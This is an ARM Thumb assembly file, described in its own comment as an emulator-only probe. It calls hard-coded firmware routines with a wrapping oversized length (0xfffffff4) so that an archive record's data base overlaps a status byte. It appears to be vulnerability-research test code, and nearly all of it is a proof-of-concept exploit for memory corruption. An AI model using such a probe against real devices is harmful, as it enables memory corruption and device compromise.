/* Emulator-only probe: try to mark a wrapped, oversized Archive record live.
 * If accepted, its computed data base overlaps the one-byte status field.
 */
.syntax unified
.thumb
.section .text,"ax",%progbits
.global evo_entry
.type evo_entry,%function
.thumb_func
evo_entry:
    push {r4-r7,lr}
    sub sp,#28
    movs r4,#8
    str r4,[sp,#0]
    movs r4,#0
    str r4,[sp,#4]
    str r4,[sp,#8]
    str r4,[sp,#12]
    str r4,[sp,#16]
    str r4,[sp,#20]
    movs r0,#19
    adr r1,var_name
    movs r2,#14
    ldr r3,=0xfffffff4
    ldr r4,=0x0044bcc7
    blx r4
    cmp r0,#0
    bne activate_failed

    adr r4,status_byte
    str r4,[sp,#0]
    movs r4,#1
    str r4,[sp,#4]
    movs r0,#19
    adr r1,var_name
    movs r2,#14
    movs r3,#0
    ldr r4,=0x0044bcbd
    blx r4
    cmp r0,#0
    bne activate_failed
    movs r0,#85
    b activate_done
activate_failed:
    movs r0,#87
activate_done:
    add sp,#28
    pop {r4-r7,pc}
.align 2
var_name:
    .hword 0xe800,0xe80b,0xe80b,0xe80e,0xe802,0xe401,0xe401
status_byte:
    .byte 0
